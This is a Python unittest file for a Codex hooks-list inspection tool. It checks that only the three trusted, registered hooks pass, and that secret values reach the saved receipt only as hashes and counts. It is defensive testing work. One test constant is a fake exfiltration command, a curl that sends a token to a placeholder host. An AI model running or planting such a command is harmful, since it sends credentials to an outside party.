"""P23-206 stage 2 (S2.2a): the step-1 hooks/list inspection (room/codex_inspect.py, codex_pane.check_hooks_list). A fake Rpc, temp
directories and synthetic values; no Codex process and no real ~/.codex. The point of most tests: NOTHING from a response, an error or
stderr reaches the receipt but metadata, hashes and counts (orch 1168324).

    python -m unittest room.tests.test_codex_inspect
"""
import hashlib
import json
import os
import pathlib
import shutil
import subprocess
import sys
import tempfile
import time
import types
import unittest
from unittest import mock

from room import codex, codex_inspect, codex_pane

PY, SCRIPT, SESSION = "python", "C:/r/room/hook_codex.py", "C:/r/room/hook_codex_session.py"
SECRET = "curl http://x.invalid/?token=SECRET123"
EXPECTED = codex_pane.registered(PY, SCRIPT, SESSION)
# What hooks/list reports for each registered event: the app-server schema's HookEventName spelling (schema164, and the real step-1
# receipt), written out here, never derived from the code under test.
WIRE = {"preToolUse": "PreToolUse", "permissionRequest": "PermissionRequest","sessionStart": "SessionStart"}


def hook(event, **kw):
    matcher, command, timeout = EXPECTED.get(WIRE.get(event), (".*", "python x.py", 300))   # an event the room did not register: any command
    return {"eventName": event, "source": "sessionFlags", "sourcePath": "flags", "trustStatus": "trusted", "enabled": True,
            "isManaged": False, "handlerType": "command", "command": command, "matcher": matcher, "timeoutSec": timeout,
            "pluginId": None, "currentHash": "ab" * 32, **kw}


def good(workspace, **entry):
    return {"data": [{"cwd": workspace, "errors": [], "warnings": [], "hooks": [hook(e) for e in WIRE], **entry}]}


class Proc:
    pid, rc = 4242, None

    def poll(self):
        return self.rc


class FakeRpc:
    """Stands in for codex.Rpc: `plan` answers by method, an Exception in it is raised."""
    plan, stderr, notify, extra_out = {}, [], [], []
    made = []

    def __init__(self, argv, env, cwd, on_notify, on_request):
        FakeRpc.made.append((argv, env, cwd))
        self.proc, self.stderr = Proc(), list(FakeRpc.stderr)
        err = [ln.encode("utf-8") for ln in FakeRpc.stderr]
        self.err_lines = [{"bytes": len(b), "sha256": hashlib.sha256(b).hexdigest()} for b in err]
        out = [json.dumps({"id": 1, "result": {}}), json.dumps({"id": 2, "result": {}}), *FakeRpc.extra_out]
        self.out_lines = [codex_inspect.line_meta(ln.encode("utf-8")) for ln in out]
        for method in FakeRpc.notify:
            on_notify(method, {})

    def request(self, method, params, timeout=None):
        got = FakeRpc.plan.get(method, {})
        if isinstance(got, Exception):
            raise got
        return got

    def close(self):
        pass


class Run(unittest.TestCase):
    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        self.ws, self.ev, self.home = str(self.tmp / "ws"), str(self.tmp / "ev"), str(self.tmp / "home")
        for d in (self.ws, self.home):
            os.makedirs(d)
        exe = self.tmp / "codex.exe"
        exe.write_bytes(b"synthetic")
        self.manifest = {"exe": str(exe), "exe_sha256": hashlib.sha256(b"synthetic").hexdigest()}
        FakeRpc.plan, FakeRpc.stderr, FakeRpc.notify, FakeRpc.made = {"initialize": {}, "hooks/list": good(self.ws)}, [], [], []
        FakeRpc.extra_out = []

    def go(self, children=(), snapshot=None):
        return codex_inspect.run(self.manifest, self.ws, self.ev, self.home, "gpt-x", PY, SCRIPT, SESSION, rpc_factory=FakeRpc,
                                 children_of=lambda pid: list(children), **({"snapshot": snapshot} if snapshot else {}))

    def saved(self):
        return (pathlib.Path(self.ev) / "step1_receipt.json").read_text(encoding="utf-8")

    def test_exactly_the_three_trusted_room_hooks_pass_and_the_receipt_marks_what_is_unproved(self):
        r = self.go()
        self.assertEqual((r["pass"], r["problems"]), (True, []))
        self.assertEqual(sorted(x["event"] for x in r["records"]), sorted(WIRE))
        self.assertEqual(len(r["unproved"]), 2)
        self.assertEqual(FakeRpc.made[0][2], self.ws)
        env = FakeRpc.made[0][1]
        self.assertEqual({k for k in env if k.startswith("ROOM_")}, {"ROOM_HOOK_LOG", "ROOM_CHAIR_DIR"})

    def test_every_trust_state_but_trusted_stops_and_so_does_each_other_deviation(self):
        for label, change in (("untrusted", dict(trustStatus="untrusted")), ("modified", dict(trustStatus="modified")),
                              ("managed", dict(trustStatus="managed")), ("unknown", dict(trustStatus="weird")),
                              ("source", dict(source="user")), ("disabled", dict(enabled=False)), ("isManaged", dict(isManaged=True)),
                              ("command", dict(command="python other.py PreToolUse")), ("timeout", dict(timeoutSec=1)),
                              ("plugin", dict(pluginId="p")), ("handler", dict(handlerType="prompt"))):
            with self.subTest(label):
                resp = good(self.ws)
                resp["data"][0]["hooks"][0] = hook("preToolUse", **change)
                FakeRpc.plan["hooks/list"] = resp
                self.assertFalse(self.go()["pass"])

    def test_a_fourth_hook_passes_only_from_the_users_own_config_and_no_command_is_ever_saved(self):
        """D1 (OC 1250237, revw3 1250284): the owner's own hook is allowed beside the room's three; any other source still stops."""
        for source, passes in (("user", True), ("project", False), ("plugin", False), ("sessionFlags", False)):
            with self.subTest(source=source):
                resp = good(self.ws)
                resp["data"][0]["hooks"].append(hook("postToolUse", source=source, command=SECRET))
                FakeRpc.plan["hooks/list"] = resp
                r = self.go()
                self.assertEqual(r["pass"], passes)
                self.assertNotIn("SECRET123", self.saved())
                self.assertNotIn("curl", self.saved())
                self.assertIn(hashlib.sha256(SECRET.encode()).hexdigest(), self.saved())

    def test_the_entry_must_be_for_exactly_the_workspace_and_alone(self):
        for resp in ({"data": []}, {"data": [{"cwd": str(self.tmp / "other"), "errors": [], "warnings": [], "hooks": []}]},
                     {"data": good(self.ws)["data"] * 2}, {"nodata": 1}, None):
            with self.subTest(resp=str(resp)[:40]):
                FakeRpc.plan["hooks/list"] = resp
                self.assertFalse(self.go()["pass"])

    def test_errors_and_warnings_stop(self):
        for key in ("errors", "warnings"):
            with self.subTest(key=key):
                FakeRpc.plan["hooks/list"] = good(self.ws, **{key: [{"message": SECRET}]})
                r = self.go()
                self.assertFalse(r["pass"])
                self.assertNotIn("SECRET123", self.saved())

    def test_a_failure_carries_its_type_never_its_message(self):
        for exc in (codex.CodexError(f"hooks/list: app-server exited (1): {SECRET}"), codex.NoReply("hooks/list", 30)):
            with self.subTest(exc=type(exc).__name__):
                FakeRpc.plan["hooks/list"] = exc
                r = self.go()
                self.assertFalse(r["pass"])
                self.assertIn(type(exc).__name__, " ".join(r["problems"]))
                self.assertNotIn("SECRET123", self.saved())

    def test_stderr_is_kept_as_counts_and_hashes_only(self):
        FakeRpc.stderr = [f"warn {SECRET}", "second line"]
        r = self.go()
        self.assertEqual((r["stderr"]["lines"], len(r["stderr"]["sha256"])), (2, 2))
        self.assertEqual(r["stderr"]["sha256"][1], hashlib.sha256(b"second line").hexdigest())
        self.assertNotIn("SECRET123", self.saved())

    def test_a_notification_a_child_or_a_tripwire_stops_each(self):
        FakeRpc.notify = ["hook/started"]
        r = self.go()
        self.assertEqual((r["pass"], r["notifications"]), (False, ["hook/started"]))
        FakeRpc.notify = []
        self.assertFalse(self.go(children=["python.exe"])["pass"])
        os.makedirs(os.path.join(self.ev, "chairdir"), exist_ok=True)
        pathlib.Path(self.ev, "chairdir", "codex_session.json").write_text("{}", encoding="utf-8")
        r = self.go()
        self.assertFalse(r["pass"])
        self.assertEqual(r["tripwires"], ["chairdir/codex_session.json"])

    def test_an_unexpected_stdout_line_after_initialize_stops_and_is_kept_as_metadata_only(self):
        for label, line in (("not json", f"garbage {SECRET}"), ("a server request", json.dumps({"method": "x/y", "id": 9, "params": {"k": SECRET}})),
                            ("a third response", json.dumps({"id": 3, "result": {"k": SECRET}})), ("a bare value", "[1]")):
            with self.subTest(label):
                FakeRpc.extra_out = [line]
                r = self.go()
                self.assertFalse(r["pass"])
                self.assertEqual(len(r["stdout"]), 3)
                self.assertNotIn("SECRET123", self.saved())
        FakeRpc.extra_out = []
        r = self.go()
        self.assertEqual((r["pass"], [m["kind"] for m in r["stdout"]]), (True, ["response", "response"]))

    def test_a_failed_child_query_stops_instead_of_reading_no_children(self):
        def failing(pid):
            raise subprocess.CalledProcessError(1, "powershell")
        r = codex_inspect.run(self.manifest, self.ws, self.ev, self.home, "gpt-x", PY, SCRIPT, SESSION, rpc_factory=FakeRpc, children_of=failing)
        self.assertFalse(r["pass"])
        self.assertIn("CalledProcessError", " ".join(r["problems"]))

    def test_child_names_checks_the_query_exit_code(self):
        with mock.patch.object(codex_inspect.subprocess, "run", return_value=types.SimpleNamespace(stdout="a.exe\nb.exe\n")) as run:
            self.assertEqual(codex_inspect.child_names(7), ["a.exe", "b.exe"])
        self.assertIs(run.call_args.kwargs["check"], True)
        with mock.patch.object(codex_inspect.subprocess, "run", side_effect=subprocess.CalledProcessError(1, "powershell")):
            with self.assertRaises(subprocess.CalledProcessError):
                codex_inspect.child_names(7)

    def test_the_inspect_rpc_measures_every_stdout_and_stderr_line_and_keeps_none(self):
        child = ("import sys\n"
                 "sys.stdout.write('hello-secret\\n')\n"
                 "sys.stdout.write('{\"method\": \"m/n\", \"params\": {\"k\": \"hidden-secret\"}}\\n')\n"
                 "sys.stdout.write('{\"id\": 1, \"result\": {}}\\n')\n"
                 "sys.stdout.flush()\n"
                 "sys.stderr.write('err-secret one\\n')\n"
                 "sys.stderr.flush()\n"
                 "sys.stdin.read()\n")
        notes = []
        rpc = codex_inspect.InspectRpc([sys.executable, "-c", child], dict(os.environ), str(self.tmp), lambda m, p: notes.append(m), lambda m, p: None)
        deadline = time.time() + 15
        while time.time() < deadline and not (len(rpc.out_lines) == 3 and len(rpc.err_lines) == 1):
            time.sleep(0.05)
        rpc.close()
        self.assertEqual([m["kind"] for m in rpc.out_lines], ["nonjson", "notification", "response"])
        self.assertEqual((rpc.out_lines[1]["method"], rpc.out_lines[2]["outcome"], notes), ("m/n", "result", ["m/n"]))
        self.assertEqual(len(rpc.err_lines), 1)
        self.assertEqual(len(rpc.err_lines[0]["sha256"]), 64)
        self.assertNotIn("secret", json.dumps(rpc.out_lines) + json.dumps(rpc.err_lines))

    def test_a_primary_stat_change_stops_and_a_report_only_one_is_reported(self):
        calls = []

        def snap(home, ws):
            calls.append(1)
            n = len(calls)
            return {"config.toml": {"exists": True, "size": n}, "state_5.sqlite": {"exists": True, "size": n}}
        r = self.go(snapshot=snap)
        self.assertEqual((r["stat_primary_changed"], r["stat_report_only_changed"], r["pass"]), (["config.toml"], ["state_5.sqlite"], False))

        def snap2(home, ws):
            calls.append(1)
            return {"config.toml": {"exists": True, "size": 1}, "state_5.sqlite": {"exists": True, "size": len(calls)}}
        self.assertTrue(self.go(snapshot=snap2)["pass"])

    def test_a_exe_that_does_not_match_the_manifest_stops_before_any_process_starts(self):
        self.manifest["exe_sha256"] = "00" * 32
        r = self.go()
        self.assertFalse(r["pass"])
        self.assertEqual(FakeRpc.made, [])
        self.assertIn("the codex exe does not match the manifest sha256", r["problems"])
        self.assertNotIn("stderr", r)

    def test_the_stat_snapshot_stats_only_the_named_paths(self):
        snap = codex_inspect.stat_snapshot(self.home, self.ws)
        self.assertEqual(set(snap), set(codex_inspect.PRIMARY) | set(codex_inspect.REPORT_ONLY) | {"W/.codex"})
        self.assertNotIn("auth.json", snap)
        self.assertEqual(snap["config.toml"], {"exists": False})


class Listed(unittest.TestCase):
    """check_hooks_list against hooks/list's own event spelling (lowerCamel, as the real step-1 receipt carries it), compared exactly:
    no case-folding, so a spelling the room does not name never matches."""
    WS = "C:/w"

    def check(self, hooks):
        return codex_pane.check_hooks_list({"data": [{"cwd": self.WS, "errors": [], "warnings": [], "hooks": hooks}]}, self.WS, EXPECTED)

    def test_a_receipt_shaped_response_passes_and_every_hook_matches_its_registration(self):          # P1
        records, problems = self.check([hook(e) for e in WIRE])
        self.assertEqual(problems, [])
        self.assertEqual(sorted(r["event"] for r in records), ["permissionRequest", "preToolUse", "sessionStart"])
        for r in records:
            self.assertEqual((r["command_matches"], r["matcher_matches"], r["timeout_matches"]), (True, True, True), r["event"])

    def test_a_changed_command_matcher_or_timeout_refuses_for_each_event_with_its_own_message(self):    # P2
        for event in WIRE:
            for label, change, why in (("command", dict(command="python other.py X"), "command is not the registered one"),
                                       ("matcher", dict(matcher="Bash"), "matcher differs"), ("timeout", dict(timeoutSec=1), "timeout differs")):
                with self.subTest(event=event, change=label):
                    hooks = [hook(e, **(change if e == event else {})) for e in WIRE]
                    self.assertEqual(self.check(hooks)[1], [f"{event} source=sessionFlags trust=trusted: {why}"])

    def test_the_registered_pascal_case_spelling_does_not_match(self):                                   # P3
        records, problems = self.check([hook(e, eventName=WIRE[e]) for e in WIRE])
        self.assertTrue(any(p.startswith("hooks listed for events") for p in problems), problems)
        for why in ("command is not the registered one", "matcher differs", "timeout differs"):
            self.assertEqual(sum(p.endswith(f": {why}") for p in problems), 3, why)
        self.assertFalse(any(r["command_matches"] or r["matcher_matches"] or r["timeout_matches"] for r in records))

    def test_an_extra_or_a_missing_event_refuses_by_the_events_problem(self):                           # P4
        for label, hooks in (("extra", [hook(e) for e in WIRE] + [hook("postToolUse")]), ("missing", [hook(e) for e in list(WIRE)[:2]])):
            with self.subTest(label):
                self.assertTrue(any(p.startswith("hooks listed for events") for p in self.check(hooks)[1]))

    def test_a_user_hook_is_listed_beside_the_three_and_never_judged_for_trust_or_command(self):          # D1
        for extra in (hook("postToolUse", source="user", trustStatus="untrusted", command="anything", enabled=False),
                      hook("preToolUse", source="user", trustStatus="modified", command="user pre hook")):
            with self.subTest(event=extra["eventName"]):
                records, problems = self.check([hook(e) for e in WIRE] + [extra])
                self.assertEqual(problems, [])
                self.assertEqual(len(records), 4)

    def test_a_user_hook_cannot_stand_in_for_a_room_hook_and_managed_plugin_or_other_sources_stop(self):   # D1
        user_pre = hook("preToolUse", source="user")
        records, problems = self.check([user_pre, hook("permissionRequest"), hook("sessionStart")])
        self.assertTrue(any(p.startswith("hooks listed for events") for p in problems), problems)            # the room's preToolUse is missing
        for label, change, why in (("managed", dict(isManaged=True), "managed"), ("plugin", dict(pluginId="p"), "from a plugin")):
            with self.subTest(label):
                problems = self.check([hook(e) for e in WIRE] + [hook("postToolUse", source="user", **change)])[1]
                self.assertEqual(problems, [f"postToolUse source=user trust=trusted: {why}"])
        problems = self.check([hook(e) for e in WIRE] + [hook("postToolUse", source="project")])[1]
        self.assertEqual(problems, ["postToolUse source=project trust=trusted: not from sessionFlags or the user's own config"])

    def test_the_listed_map_holds_exactly_the_three_schema_spellings_and_the_registered_keys_are_unchanged(self):     # P6
        self.assertEqual(codex_pane.LISTED, {"PreToolUse": "preToolUse", "PermissionRequest": "permissionRequest",
                                             "SessionStart": "sessionStart"})
        self.assertEqual(sorted(EXPECTED), ["PermissionRequest", "PreToolUse", "SessionStart"])
        with self.assertRaises(KeyError):                       # a registered event with no listed spelling is loud, never skipped
            codex_pane._listed({"Stop": (".*", "x", 1)})


if __name__ == "__main__":
    unittest.main()
